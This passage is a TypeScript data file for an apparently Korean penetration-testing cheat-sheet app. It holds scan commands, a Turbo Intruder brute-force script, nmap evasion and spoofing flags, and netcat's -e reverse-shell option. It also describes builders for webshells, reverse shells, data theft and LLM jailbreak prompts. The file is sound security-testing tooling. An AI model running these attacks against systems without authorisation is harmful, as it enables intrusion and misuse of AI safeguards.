export interface CheatSheetOption {
  id: string
  flag: string
  label: string
  description: string
  needsValue?: boolean
  placeholder?: string
  /** 목적별 레이아웃 분리에 쓰는 섹션 이름(예: '오픈포트 점검'). 지정 안 하면 '공통 옵션'으로 묶인다. 이 필드가 있는 옵션이 하나도 없는 도구는 기존처럼 평평한 단일 목록으로 렌더링된다. */
  section?: string
}

export interface CheatSheetTool {
  id: string
  name: string
  base: string
  /** 옵션과 별개로 항상 명령어 끝에 붙는 대상(호스트/URL 등) 입력칸. 지정하지 않으면 표시하지 않는다. */
  targetPlaceholder?: string
  /** 대상과 별개로 항상 보이는 포트 전용 입력칸(쉼표로 여러 개 지정 가능). 지정하면 options 배열 중 id가 'p'인 옵션과 자동으로 연동되고, 그 옵션은 체크박스 목록에서는 숨겨진다(중복 UI 방지). */
  portPlaceholder?: string
  /** true면 대상 입력에서 http://·https:// 스킴을 입력 즉시 자동으로 제거한다(이 도구의 대상은 URL이 아닌 호스트/IP/도메인이어야 함). */
  stripUrlScheme?: boolean
  /** 선택된 옵션을 이어붙일 때 쓰는 구분자. 기본은 공백이며, SQL 구문·콘솔 명령처럼 줄 단위 참고용인 도구는 개행을 쓴다. */
  joiner?: string
  note?: string
  options: CheatSheetOption[]
}

export interface CheatSheetQuickStart {
  id: string
  label: string
  description: string
  command: string
  expected: string
  caution: string
}

export interface CheatSheetCategory {
  id: string
  name: string
  tools: CheatSheetTool[]
}

/**
 * 옵션을 모두 외우지 않아도 점검 목적에 맞는 최소 명령부터 시작하도록 제공한다.
 * <TARGET>, <URL>, <PATH>는 승인된 실제 대상으로 바꾼다.
 */
export const CHEATSHEET_QUICK_STARTS: Record<string, CheatSheetQuickStart[]> = {
  nmap: [
    { id: 'service-inventory', label: '서비스 인벤토리', description: '상위 100개 포트에서 서비스와 버전을 낮은 부하로 확인한다.', command: 'nmap -sV --top-ports 100 --open -oN service-inventory.txt <TARGET>', expected: '열린 포트, 서비스명, 추정 버전이 service-inventory.txt에 저장된다.', caution: '승인된 IP·도메인만 입력하고, 운영 환경의 허용 시간·속도를 먼저 확인한다.' },
    { id: 'web-surface', label: '웹 서비스 확인', description: '이미 확인된 80·443 포트의 제목과 보안 헤더를 확인한다.', command: 'nmap -p 80,443 -sV --script http-title,http-headers -oN web-surface.txt <TARGET>', expected: 'HTTP 제목과 헤더가 web-surface.txt에 기록된다.', caution: '포트 발견 전 전체 스캔을 반복하지 말고, 범위에 포함된 웹 서비스에만 사용한다.' },
    { id: 'tls-cipher-check', label: 'TLS/SSL 취약 버전·cipher 확인', description: 'SSL이 적용된 포트에서 지원하는 TLS 버전과 cipher suite 등급을 확인한다.', command: 'nmap -p [SSL 적용 포트] --script ssl-enum-ciphers -oN tls-check.txt <TARGET>', expected: '지원하는 TLS 버전·cipher suite 목록과 등급이 tls-check.txt에 기록된다.', caution: 'TLSv1.2 이하 지원 또는 B 이하 등급 cipher suite가 있으면 취약으로 판단한다. nmap으로 등급 판정이 애매하면 Burp Suite SSL Scanner, sslyze/sslscan, 또는 ssllabs.com 결과로 교차 확인한다.' },
  ],
  curl: [
    { id: 'capture-response', label: '응답·헤더 분리 저장', description: '화면이 아닌 실제 HTTP 응답을 본문과 헤더로 나눠 보관한다.', command: 'curl -sS -D response-headers.txt -o response-body.html -w "HTTP %{http_code} | %{time_total}s\\n" <URL>', expected: '상태 코드와 응답 시간이 화면에, 헤더·본문이 별도 파일에 남는다.', caution: '인증 쿠키나 Authorization 헤더를 명령·저장 파일·공유 로그에 남기지 않는다.' },
    { id: 'redirect-headers', label: '리다이렉트·보안 헤더 확인', description: 'HEAD 요청으로 리다이렉트 체인과 보안 관련 응답 헤더를 빠르게 확인한다.', command: 'curl -sS -I -L <URL>', expected: '각 응답의 상태 코드, Location, 보안 헤더를 확인할 수 있다.', caution: 'HEAD가 지원되지 않는 서비스도 있으므로, 실패 시 안전한 GET 재확인이 필요하다.' },
  ],
  find: [
    { id: 'world-writable', label: '과도한 쓰기 권한 찾기', description: '지정 경로 아래에서 모든 사용자가 쓸 수 있는 일반 파일을 찾는다.', command: 'find <PATH> -type f -perm -002 -print', expected: '검토가 필요한 world-writable 파일 경로가 출력된다.', caution: '결과만 확인한다. 자동 삭제·권한 변경은 소유자와 영향도를 검토한 뒤 별도로 수행한다.' },
    { id: 'suid-review', label: 'SUID 파일 목록', description: '권한 상승 위험 검토가 필요한 SUID 일반 파일을 나열한다.', command: 'find <PATH> -type f -perm -4000 -ls', expected: 'SUID 권한 파일의 소유자·권한·경로가 출력된다.', caution: '시스템 기본 파일도 포함될 수 있다. 파일명만으로 취약하다고 판정하지 않는다.' },
  ],
  whoami: [
    { id: 'identity-and-privileges', label: '현재 계정·권한 확인', description: 'Windows에서 사용자, 그룹, 권한 토큰을 한 번에 확인한다.', command: 'whoami /all', expected: '현재 사용자 SID, 그룹 멤버십, 활성 권한이 출력된다.', caution: '출력에는 조직·계정 정보가 포함될 수 있으므로 외부 공유 전 마스킹한다.' },
  ],
  tcpdump: [
    { id: 'bounded-http-capture', label: '제한된 HTTP 캡처', description: '지정 인터페이스의 HTTP 통신을 100개 패킷까지만 저장한다.', command: 'sudo tcpdump -i <INTERFACE> -nn -c 100 -w web-check.pcap port 80', expected: 'web-check.pcap에 제한된 패킷 캡처가 저장된다.', caution: '패킷에는 세션·개인정보가 포함될 수 있다. 허가된 구간에서 최소 수집 원칙을 적용한다.' },
  ],
  'burp-suite': [
    {
      id: 'turbo-intruder-wordlist', label: 'Turbo Intruder — 워드리스트 대입', description: '표준 Intruder보다 훨씬 빠르게(동시 커넥션·파이프라이닝) 디렉터리·파라미터 브루트포스를 돌릴 때 쓰는 기본 스크립트. Intruder 탭에서 우클릭 → Extensions → Turbo Intruder 로 연 뒤 이 코드로 교체한다.',
      command: `def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False
                           )

    for word in open(r'<워드리스트 경로>'):
        time.sleep(0.3)  # 너무 빠르면 대상이 요청을 놓치거나 차단할 수 있음(안정적이면 주석 처리 가능)
        engine.queue(target.req, word.rstrip())


def handleResponse(req, interesting):
    # req.status, req.wordcount, req.length, req.response 사용 가능
    if req.status != 101:
        table.add(req)`,
      expected: '결과표에 상태 코드·길이별로 응답이 쌓인다. 필터/정렬로 기본 응답과 다른(200·301·302, 길이 차이) 항목만 골라 확인한다.',
      caution: '동시 연결 수·요청 속도를 대상 환경에 맞게 낮춘다 — 허가 범위 밖에서 과도한 트래픽은 DoS로 간주될 수 있다. time.sleep을 쓰려면 스크립트 최상단에 import time이 있어야 한다.',
    },
  ],
}

export const CHEATSHEET_CATEGORIES: CheatSheetCategory[] = [
  {
    id: 'payloads',
    name: '페이로드 빌더',
    tools: [
      {
        id: 'xss-payloads', name: 'XSS 페이로드', base: '', options: [],
        note: '삽입 위치·벡터·실행 코드·우회 기법을 조합해 컨텍스트별 XSS 페이로드를 만듭니다.',
      },
      {
        id: 'sqli-payloads', name: 'SQL Injection 페이로드', base: '', options: [],
        note: 'DBMS·삽입 컨텍스트·기법(UNION·에러·불리언·시간·스태킹)을 골라 범용 인젝션 문자열을 만듭니다. DB 엔진별 전용 점검 구문은 "데이터베이스 (SQL)" 카테고리의 SQL Injection 테스트 구문을 참고하십시오.',
      },
      {
        id: 'ssrf-payloads', name: 'SSRF 페이로드', base: '', options: [],
        note: '클라우드 메타데이터·내부 서비스·gopher 등 대상과 IP 표기 우회·인코딩을 조합합니다.',
      },
      {
        id: 'csrf-payloads', name: 'CSRF PoC', base: '', options: [],
        note: 'GET/POST form/JSON 방식별 자동제출 PoC HTML 을 생성합니다.',
      },
      {
        id: 'clickjacking-poc', name: 'iframe 삽입 확인', base: '', options: [],
        note: '승인된 대상 페이지가 iframe에 표시되는지 확인합니다. 표시된다는 사실만으로 민감 동작의 악용 영향까지 확정되지는 않습니다.',
      },
      {
        id: 'advanced-payloads', name: 'SSTI / XXE / 역직렬화', base: '', options: [],
        note: '템플릿 엔진별 수식 평가·RCE 구문(SSTI), 파일 열람·SSRF·OOB용 DTD(XXE), 언어별 역직렬화 가젯 체인 실행 명령(ysoserial/phpggc/pickle)을 참고용으로 제공합니다.',
      },
      {
        id: 'lfi-payloads', name: 'LFI / Path Traversal', base: '', options: [],
        note: '트래버설 변형(인코딩·더블 인코딩·널바이트)과 PHP wrapper(php://filter, expect://, data://) 조합을 생성합니다.',
      },
      {
        id: 'http-smuggling', name: 'HTTP Request Smuggling', base: '', options: [],
        note: 'CL.TE/TE.CL/TE.TE 조합의 raw HTTP 요청 전문과 netcat 전송 안내를 생성합니다.',
      },
      {
        id: 'error-inducer', name: '오류 유발 요청 빌더', base: '', options: [],
        note: '호스트·대상 경로를 입력하면 자주 빠뜨리는 HTTP 메서드·에러 유발 경로·헤더별 curl 명령을 추천합니다. 커스텀 에러 페이지 누락, 호스트 헤더 신뢰, 경로/헤더 파싱 결함을 점검할 때 사용합니다.',
      },
      {
        id: 'cors-misconfig', name: 'CORS 미스컨피그 테스트', base: '', options: [],
        note: 'Origin 반사·null Origin·서브도메인 우회·credentials 노출 여부를 확인하는 curl 명령을 생성합니다.',
      },
      {
        id: 'header-security-check', name: '웹 헤더 보안 점검 (Bambda)', base: '', options: [],
        note: 'CSP·HSTS·X-Content-Type-Options 등 필수 보안 헤더가 빠진 응답을 찾는 Burp Bambda 필터를 생성합니다. 호스트·하위 도메인 여부·점검할 헤더를 고르면 Burp Proxy/Logger에 바로 붙여넣을 수 있는 Bambda 코드가 나옵니다.',
      },
      {
        id: 'file-upload-payloads', name: '파일 업로드 취약점 페이로드', base: '', options: [],
        note: '확장자 우회, MIME/Content-Type 스푸핑, 매직바이트 폴리글랏, ZIP Slip, ImageTragick 페이로드 예시를 제공합니다.',
      },
      {
        id: 'oauth-sso-payloads', name: 'OAuth/SSO 점검', base: '', options: [],
        note: 'redirect_uri 변조 변형, state/PKCE 누락 점검, 토큰 유출 경로 체크리스트를 제공합니다.',
      },
      {
        id: 'webshell-payloads', name: '웹쉘 레퍼런스', base: '', options: [],
        note: 'PHP/JSP/ASPX/ASP/Perl 언어별 최소 동작 웹쉘 소스를 파라미터명 커스터마이즈해 생성합니다.',
      },
      { id: 'reverse-shell', name: '역쉘(Reverse Shell) 원라이너', base: '', options: [] },
      { id: 'os-command-injection', name: 'OS Command Injection 페이로드', base: '', options: [] },
      { id: 'prompt-injection', name: '프롬프트 인젝션', base: '', options: [], note: 'LLM 대상 프롬프트 인젝션 시나리오와 탈옥 패턴을 테스트합니다.' },
    ],
  },
  {
    id: 'decoder',
    name: '인코더 · 디코더',
    tools: [
      {
        id: 'smart-decoder', name: '스마트 디코더', base: '', options: [],
        note: '값을 붙여넣으면 인코딩/해시 포맷을 자동 판별해 디코딩하고, 디코딩 결과를 수정하면 원래 포맷으로 즉시 재인코딩합니다.',
      },
      {
        id: 'smart-decoder-tree', name: '스마트 디코더 (트리)', base: '', options: [],
        note: '복합 인코딩(이중 인코딩, base64 안에 hex 등)을 한 가지로 단정하지 않고 가능한 모든 디코딩 경로를 트리로 펼쳐서 보여줍니다. 평문처럼 보이는 가지를 강조 표시합니다. 기존 "스마트 디코더"는 한 가지 최적 경로만 보여주는 단순한 버전으로 그대로 유지됩니다 — 용도에 따라 골라 쓰세요.',
      },
      { id: 'json-xml-formatter', name: 'JSON/XML 포맷터', base: '', options: [],
        note: 'JSON 또는 XML을 붙여넣으면 형식을 자동 감지해 들여쓰기/줄바꿈합니다. 입력·결과 박스 안에서 Cmd/Ctrl+F로 박스 내부만 검색할 수 있습니다.' },
      { id: 'request-to-curl', name: 'HTTP 요청 → curl 변환', base: '', options: [],
        note: 'Burp 등의 raw HTTP 요청을 실행 가능한 curl 명령어로 변환합니다.' },
      { id: 'graphql-introspection', name: 'GraphQL 쿼리 생성기', base: '', options: [], note: 'Introspection JSON 또는 SDL에서 Query/Mutation 템플릿을 생성합니다. 브라우저 내에서만 처리됩니다.' },
      { id: 'saml-analyzer', name: 'SAML 디코더 / XSW 테스트', base: '', options: [], note: 'SAMLResponse를 디코딩하고 서명 검증 테스트용 XSW 변형을 만듭니다.' },
      { id: 'js-library-vuln-scanner', name: 'JS 라이브러리 취약점 탐지', base: '', options: [], note: 'HTML/스크립트 URL/버전 배너에서 JavaScript 라이브러리 버전을 추출해 내장 권고 DB와 비교합니다.' },
      { id: 'wsdl-to-soap', name: 'WSDL → SOAP 생성기', base: '', options: [], note: 'WSDL operation에서 SOAP 1.1/1.2 요청 envelope를 생성합니다.' },
      {
        id: 'image-code-converter', name: '이미지 ↔ 코드 변환기', base: '', options: [],
        note: '이미지를 Base64/Hex/Ascii85/URL 인코딩, C/Python/JS 바이트 배열, XBM/XPM으로 변환하거나 반대로 그 코드를 다시 이미지로 복원합니다. 파일 업로드 취약점 검증용으로, 열면 진단 마커 텍스트가 보이는 테스트 이미지도 생성할 수 있습니다. 전부 브라우저 안에서만 처리됩니다.',
      },
      {
        id: 'rainbow-crack', name: '레인보우 테이블 크랙', base: '', options: [],
        note: '해시값만 넣으면 내장 사전으로 크랙을 시도하고, 원본값을 넣으면 MD5/SHA1/SHA256/SHA384/SHA512 를 계산합니다(해시값을 같이 넣으면 일치 여부 검증). 전부 브라우저 안에서만 계산됩니다.',
      },
      {
        id: 'jwt-forge', name: 'JWT 위조/분석', base: '', options: [],
        note: 'JWT 디코딩, alg:none 변조, RS256→HS256 key confusion 재서명, kid 조작, 약한 시크릿 사전대입 명령을 생성합니다.',
      },
    ],
  },
  {
    id: 'cloud-config',
    name: '클라우드 설정 점검',
    tools: [
      {
        id: 'cloud-misconfig', name: '클라우드(AWS/IMDS) 점검', base: '', options: [],
        note: 'AWS/GCP/Azure 등 IMDS 메타데이터 탈취, ECS 컨테이너 메타데이터 탈취, S3 버킷 ACL/권한 점검 명령을 제공합니다.',
      },
      { id: 'cloud-storage-check', name: '클라우드 스토리지 버킷 권한 점검', base: '', options: [] },
    ],
  },
  {
    id: 'cdn',
    name: 'CDN / 프록시',
    tools: [
      {
        id: 'cdn-proxy-bypass', name: 'CDN / 프록시 우회 빌더', base: '', options: [],
        note: '캐시 확장자·쿼리 변형, 신뢰 헤더 비교, 애플리케이션 내부 경로 정규화와 원본 IP 후보의 읽기 전용 응답 헤더 확인을 제공합니다.',
      },
      {
        id: 'cdn-cache-behavior', name: 'CDN 캐시 동작 비교', base: '', options: [],
        note: '승인된 URL에 HEAD 요청만 보내 기준 경로·확장자·쿼리 변형의 캐시 관련 응답 헤더를 비교합니다. 인증 정보나 요청 본문은 보내지 않으며, HEAD 결과만으로 취약점을 확정하지 않습니다.',
      },
    ],
  },
  {
    id: 'techstack',
    name: 'BaaS · 기술 스택 지문',
    tools: [
      {
        id: 'modern-stack-recon', name: '모던 솔루션 경로 · BaaS 권한 점검', base: '', options: [],
        note: 'Spring Boot 관리 경로, Swagger/OpenAPI·GraphQL, 프런트엔드 메타데이터를 HEAD 요청으로 확인하고 Firebase/Supabase 권한 점검 명령을 제공합니다. 응답 본문은 가져오지 않습니다.',
      },
      {
        id: 'stack-fingerprint', name: '응답 헤더 기술 단서 분석', base: '', options: [],
        note: '직접 관측한 응답 헤더에서 서버·프레임워크·세션 쿠키 단서를 정리합니다. 버전과 제품은 위장·프록시 변경 가능성이 있어 확정값이 아닌 약한 단서로 표시합니다.',
      },
    ],
  },
  {
    id: 'git-secrets',
    name: 'Git / 시크릿 노출',
    tools: [
      { id: 'git-secrets-exposure', name: '소스/시크릿 노출 점검 (.git, .env)', base: '', options: [] },
      {
        id: 'release-artifact-check', name: '배포 산출물 경로 확인', base: '', options: [],
        note: '승인된 웹 루트에서 빌드·릴리스 파일 후보에 제한 시간의 HEAD 요청을 일괄 생성합니다. 응답 본문·파일 다운로드는 수행하지 않으며, 상태 코드만으로 노출 여부를 확정하지 않습니다.',
      },
    ],
  },
  {
    id: 'dns-takeover',
    name: 'DNS / 서브도메인',
    tools: [
      { id: 'dns-takeover-check', name: 'DNS Zone Transfer / 서브도메인 테이크오버', base: '', options: [] },
      {
        id: 'dns-delegation-audit', name: 'DNS 위임·DNSSEC 일관성 점검', base: '', options: [],
        note: '승인된 도메인의 부모·자식 NS, DS·DNSKEY와 재귀 리졸버 응답을 비교하는 dig 명령을 제공합니다. Zone Transfer나 하위 도메인 대량 추측은 수행하지 않습니다.',
      },
    ],
  },
  {
    id: 'network-recon',
    name: '네트워크 스캔 / 정찰',
    tools: [
      {
        id: 'nmap', name: 'Nmap', base: 'nmap', targetPlaceholder: '대상 IP 또는 도메인', stripUrlScheme: true, portPlaceholder: '예: 80,443,8000-8100',
        options: [
          { id: 'sV', section: '인프라 점검', flag: '-sV', label: '서비스/버전 탐지', description: '열린 포트에서 실행 중인 서비스와 버전 정보를 확인합니다.' },
          { id: 'sC', section: '인프라 점검', flag: '-sC', label: '기본 스크립트 실행', description: '대표적인 NSE 스크립트 세트로 기본 정보를 수집합니다.' },
          { id: 'A', section: '인프라 점검', flag: '-A', label: '종합 탐지', description: 'OS 탐지·버전 탐지·스크립트 스캔·traceroute를 한 번에 수행합니다.' },
          { id: 'sS', section: '오픈포트 점검', flag: '-sS', label: 'SYN 스텔스 스캔', description: '완전한 TCP 연결 없이 포트 상태를 확인해 상대적으로 은밀합니다(기본 스캔 방식, root 권한 필요).' },
          { id: 'sT', section: '오픈포트 점검', flag: '-sT', label: 'TCP Connect 스캔', description: '완전한 3-way handshake로 연결합니다. root 권한이 없거나 -sS를 못 쓸 때의 대안.' },
          { id: 'sA', section: '오픈포트 점검', flag: '-sA', label: 'ACK 스캔', description: '방화벽 규칙(어떤 포트가 필터링되는지)을 파악할 때 씁니다. 포트가 열려있는지는 안 알려줌.' },
          { id: 'sW', section: '오픈포트 점검', flag: '-sW', label: 'Window 스캔', description: 'ACK 스캔과 비슷하지만 TCP 윈도우 크기 차이로 열림/닫힘까지 구분 가능한 경우가 있습니다.' },
          { id: 'sM', section: '오픈포트 점검', flag: '-sM', label: 'Maimon 스캔', description: 'FIN/ACK 패킷으로 일부 BSD 계열 방화벽을 우회 탐지합니다.' },
          { id: 'sF', section: '오픈포트 점검', flag: '-sF', label: 'FIN 스캔', description: 'SYN 없이 FIN만 보내 일부 방화벽/IDS를 우회하는 스텔스 스캔입니다.' },
          { id: 'sX', section: '오픈포트 점검', flag: '-sX', label: 'Xmas 스캔', description: 'FIN·PSH·URG 플래그를 동시에 세워 보내는 스텔스 스캔입니다(크리스마스 트리처럼 불이 켜짐).' },
          { id: 'sN', section: '오픈포트 점검', flag: '-sN', label: 'Null 스캔', description: '플래그를 아예 세우지 않고 보내는 스텔스 스캔입니다. Windows 대상에는 잘 안 통함.' },
          { id: 'p-', section: '오픈포트 점검', flag: '-p-', label: '전체 포트 스캔', description: '1~65535번 포트를 모두 검사합니다(기본은 상위 1000개만).' },
          { id: 'p', section: '오픈포트 점검', flag: '-p', label: '포트 범위 직접 지정', description: '특정 포트만 검사합니다. 쉼표·범위 조합 가능.', needsValue: true, placeholder: '80,443,8000-8100' },
          { id: 'F', section: '오픈포트 점검', flag: '-F', label: '빠른 스캔(상위 100개)', description: '상위 1000개 대신 가장 흔한 100개 포트만 검사해 속도를 높입니다.' },
          { id: 'T0', section: '공통 옵션', flag: '-T0', label: '타이밍: Paranoid', description: '가장 느림(IDS 탐지 회피용, 요청 사이 5분 대기). 매우 은밀한 진단에만.' },
          { id: 'T1', section: '공통 옵션', flag: '-T1', label: '타이밍: Sneaky', description: 'IDS 탐지를 피하기 위한 느린 속도(요청 사이 15초 대기).' },
          { id: 'T2', section: '공통 옵션', flag: '-T2', label: '타이밍: Polite', description: '대역폭/대상 부하를 줄이는 완만한 속도.' },
          { id: 'T3', section: '공통 옵션', flag: '-T3', label: '타이밍: Normal (기본값)', description: '별도 지정 없을 때의 기본 속도.' },
          { id: 'T4', section: '공통 옵션', flag: '-T4', label: '타이밍: Aggressive', description: '스캔 속도를 높이되 과도하게 공격적이지는 않은 수준입니다. 안정적인 네트워크에서 흔히 씀.' },
          { id: 'T5', section: '공통 옵션', flag: '-T5', label: '타이밍: Insane', description: '가장 빠름. 정확도가 떨어질 수 있고 대상에 부하를 크게 줄 수 있어 승인 없이는 주의.' },
          { id: 'top-ports', section: '오픈포트 점검', flag: '--top-ports', label: '상위 포트만 스캔', description: '자주 쓰이는 상위 N개 포트만 빠르게 검사합니다.', needsValue: true, placeholder: '100' },
          { id: 'Pn', section: '오픈포트 점검', flag: '-Pn', label: '호스트 탐색 생략', description: 'ping에 응답하지 않는 대상도 강제로 스캔합니다.' },
          { id: 'PS', section: '오픈포트 점검', flag: '-PS', label: 'TCP SYN 핑', description: '지정한 포트로 SYN을 보내 호스트 생존을 확인합니다(ICMP가 막혀있을 때 유용).', needsValue: true, placeholder: '80,443' },
          { id: 'PA', section: '오픈포트 점검', flag: '-PA', label: 'TCP ACK 핑', description: '지정한 포트로 ACK를 보내 호스트 생존을 확인합니다.', needsValue: true, placeholder: '80,443' },
          { id: 'PU', section: '오픈포트 점검', flag: '-PU', label: 'UDP 핑', description: '지정한 UDP 포트로 핑을 보내 호스트 생존을 확인합니다.', needsValue: true, placeholder: '53,161' },
          { id: 'PE', section: '오픈포트 점검', flag: '-PE', label: 'ICMP Echo 핑', description: '전통적인 ping(ICMP Echo Request)으로 호스트 생존을 확인합니다.' },
          { id: 'sU', section: '오픈포트 점검', flag: '-sU', label: 'UDP 포트 스캔', description: 'DNS·SNMP 등 UDP 기반 서비스를 점검할 때 사용합니다. TCP보다 훨씬 느림.' },
          { id: 'O', section: '인프라 점검', flag: '-O', label: 'OS 탐지', description: '응답 패턴을 분석해 대상의 운영체제를 추정합니다.' },
          { id: 'sn', section: '오픈포트 점검', flag: '-sn', label: '핑 스캔(포트 스캔 생략)', description: '포트는 검사하지 않고 살아있는 호스트만 빠르게 확인합니다.' },
          { id: 'open', section: '오픈포트 점검', flag: '--open', label: '열린 포트만 표시', description: '닫히거나 필터링된 포트는 결과에서 제외합니다.' },
          { id: 'reason', section: '오픈포트 점검', flag: '--reason', label: '판정 근거 표시', description: '각 포트 상태를 어떤 패킷/응답으로 판단했는지 함께 표시합니다.' },
          { id: 'script-safe', section: '인프라 점검', flag: '--script=safe', label: 'NSE: 안전한 스크립트만', description: '대상에 해를 끼치지 않는 것으로 분류된 스크립트만 실행합니다.' },
          { id: 'script-default', section: '인프라 점검', flag: '--script=default', label: 'NSE: 기본 스크립트 세트', description: '-sC와 동일한 기본 스크립트 카테고리입니다.' },
          { id: 'script-discovery', section: '인프라 점검', flag: '--script=discovery', label: 'NSE: 정보 수집 스크립트', description: '추가 서비스 정보를 최대한 끌어내는 스크립트 카테고리입니다.' },
          { id: 'script-auth', section: '인프라 점검', flag: '--script=auth', label: 'NSE: 인증 관련 스크립트', description: '기본 자격증명·인증 우회 여부 등을 점검하는 스크립트 카테고리입니다.' },
          { id: 'script-vuln', section: '인프라 점검', flag: '--script=vuln', label: '취약점 탐지 스크립트', description: '알려진 취약점 패턴을 NSE 스크립트로 점검합니다.' },
          { id: 'script-http-enum', section: '인프라 점검', flag: '--script=http-enum', label: 'NSE: 웹 경로 열거', description: '흔한 웹 디렉터리·파일 존재 여부를 확인합니다(콘텐츠 스캐너와 유사한 역할).' },
          { id: 'script-http-methods', section: '인프라 점검', flag: '--script=http-methods', label: 'NSE: 허용 HTTP 메서드', description: 'PUT·DELETE·TRACE 등 위험할 수 있는 메서드가 열려있는지 확인합니다.' },
          { id: 'script-http-robots', section: '인프라 점검', flag: '--script=http-robots.txt', label: 'NSE: robots.txt 확인', description: 'robots.txt에 명시된, 공개하고 싶지 않았을 경로를 뽑아줍니다.' },
          { id: 'script-ssl-cert', section: '인증서 점검', flag: '--script=ssl-cert', label: 'NSE: SSL 인증서 정보', description: '인증서 발급자·만료일·SAN 등을 확인합니다.' },
          { id: 'version-intensity', section: '인프라 점검', flag: '--version-intensity', label: '버전 탐지 강도', description: '0(가벼움)~9(철저함) -sV의 탐지 강도를 조절합니다.', needsValue: true, placeholder: '0-9' },
          { id: 'oN', section: '공통 옵션', flag: '-oN', label: '결과를 텍스트로 저장', description: '스캔 결과를 지정한 파일에 사람이 읽기 쉬운 형식으로 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'oX', section: '공통 옵션', flag: '-oX', label: 'XML로 저장', description: '다른 도구(파서, 리포트 생성기)와 연동하기 좋은 XML 형식으로 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'oG', section: '공통 옵션', flag: '-oG', label: 'grepable 형식으로 저장', description: 'grep·awk로 스크립팅하기 쉬운 한 줄 형식으로 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'oA', section: '공통 옵션', flag: '-oA', label: '모든 형식으로 저장', description: '텍스트·XML·grepable 형식을 한 번에 저장합니다.', needsValue: true, placeholder: '파일 접두어' },
          { id: 'f', section: '인프라 점검', flag: '-f', label: '패킷 조각화', description: '일부 방화벽·IDS 탐지를 우회하기 위해 패킷을 잘게 나눠 보냅니다.' },
          { id: 'mtu', section: '인프라 점검', flag: '--mtu', label: '사용자 지정 MTU', description: '패킷을 지정한 MTU 배수로 조각화합니다(8의 배수만 허용). -f보다 세밀한 조각화 우회.', needsValue: true, placeholder: '24' },
          { id: 'D', section: '인프라 점검', flag: '-D', label: '디코이(가짜 발신지) 스캔', description: '가짜 IP들과 섞어 보내 실제 스캔 출처를 숨깁니다(로그 분석 난독화, 실전 차단 우회 목적 아님).', needsValue: true, placeholder: 'decoy1,decoy2,ME' },
          { id: 'S', section: '인프라 점검', flag: '-S', label: '발신지 IP 위조', description: '패킷의 발신지 주소를 지정한 IP로 위조합니다(응답을 못 받을 수 있음, 승인된 테스트 환경 한정).', needsValue: true, placeholder: '스푸핑할 IP' },
          { id: 'source-port', section: '인프라 점검', flag: '--source-port', label: '발신지 포트 지정', description: '53(DNS)·20(FTP-DATA) 등으로 고정해 일부 방화벽 허용 규칙을 우회 시도합니다.', needsValue: true, placeholder: '53' },
          { id: '6', section: '인프라 점검', flag: '-6', label: 'IPv6 스캔', description: 'IPv6 주소를 대상으로 스캔합니다.' },
          { id: 'exclude', section: '인프라 점검', flag: '--exclude', label: '대상에서 제외', description: '스캔 범위 안이라도 지정한 호스트/대역은 건너뜁니다.', needsValue: true, placeholder: '192.168.0.5,10.0.0.0/24' },
          { id: 'dns-servers', section: '인프라 점검', flag: '--dns-servers', label: '사용할 DNS 서버 지정', description: '이름 해석에 시스템 기본 DNS 대신 지정한 서버를 씁니다.', needsValue: true, placeholder: '8.8.8.8' },
          { id: 'n', section: '공통 옵션', flag: '-n', label: 'DNS 조회 생략', description: '이름 해석을 건너뛰어 속도를 높입니다.' },
          { id: 'v', section: '공통 옵션', flag: '-v', label: '상세 출력', description: '스캔 진행 상황을 자세히 표시합니다.' },
          { id: 'd', section: '공통 옵션', flag: '-d', label: '디버그 출력', description: '스캔 동작을 매우 상세한 디버그 수준으로 표시합니다.' },
        ],
      },
      {
        id: 'netcat', name: 'Netcat (nc)', base: 'nc', targetPlaceholder: '호스트 포트', stripUrlScheme: true,
        options: [
          { id: 'l', flag: '-l', label: '리슨 모드', description: '지정한 포트에서 연결을 대기합니다.' },
          { id: 'v', flag: '-v', label: '상세 출력', description: '연결 상태를 화면에 표시합니다.' },
          { id: 'p', flag: '-p', label: '로컬 포트 지정', description: '리슨 모드에서 사용할 로컬 포트를 지정합니다.', needsValue: true, placeholder: '포트' },
          { id: 'z', flag: '-z', label: '포트 스캔 모드', description: '데이터 전송 없이 연결 가능 여부만 확인합니다.' },
          { id: 'n', flag: '-n', label: 'DNS 조회 생략', description: 'IP만으로 접속해 속도를 높입니다.' },
          { id: 'e', flag: '-e', label: '연결 시 프로그램 실행', description: '리버스·바인드 셸 구성에 사용됩니다.', needsValue: true, placeholder: '프로그램 경로' },
          { id: 'u', flag: '-u', label: 'UDP 모드', description: 'TCP 대신 UDP로 통신합니다.' },
          { id: 'k', flag: '-k', label: '연결 종료 후 재대기', description: '리슨 모드에서 연결이 끊겨도 계속 대기합니다.' },
          { id: 'w', flag: '-w', label: '타임아웃 지정', description: '연결 대기 시간을 초 단위로 지정합니다.', needsValue: true, placeholder: '초' },
          { id: '4', flag: '-4', label: 'IPv4만 사용', description: 'IPv6은 시도하지 않고 IPv4로만 접속합니다.' },
        ],
      },
    ],
  },
  {
    id: 'web-attack',
    name: '웹 공격 / 퍼징',
    tools: [
      {
        id: 'nikto', name: 'Nikto', base: 'nikto',
        options: [
          { id: 'h', flag: '-h', label: '대상 지정', description: '점검할 웹 서버의 URL 또는 IP 주소를 지정합니다.', needsValue: true, placeholder: 'URL 또는 IP' },
          { id: 'p', flag: '-p', label: '포트 지정', description: '기본(80/443)이 아닌 다른 포트를 점검할 때 사용합니다.', needsValue: true, placeholder: '포트' },
          { id: 'o', flag: '-o', label: '결과 저장', description: '점검 결과를 파일로 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'Format', flag: '-Format', label: '출력 형식 지정', description: '저장할 결과 파일의 형식을 지정합니다.', needsValue: true, placeholder: 'htm/csv/txt 등' },
          { id: 'Tuning', flag: '-Tuning', label: '테스트 종류 선택', description: '특정 범주의 테스트만 골라서 실행합니다.', needsValue: true, placeholder: '테스트 번호' },
          { id: 'ssl', flag: '-ssl', label: 'SSL 강제 사용', description: '대상을 HTTPS로 강제 접속해 점검합니다.' },
          { id: 'nossl', flag: '-nossl', label: 'SSL 사용 안 함', description: 'HTTPS 여부와 무관하게 SSL 없이 점검합니다.' },
          { id: 'id', flag: '-id', label: '기본 인증 자격증명 지정', description: "'사용자:비밀번호' 형식으로, 기본 인증이 걸린 사이트를 점검합니다.", needsValue: true, placeholder: '사용자:비밀번호' },
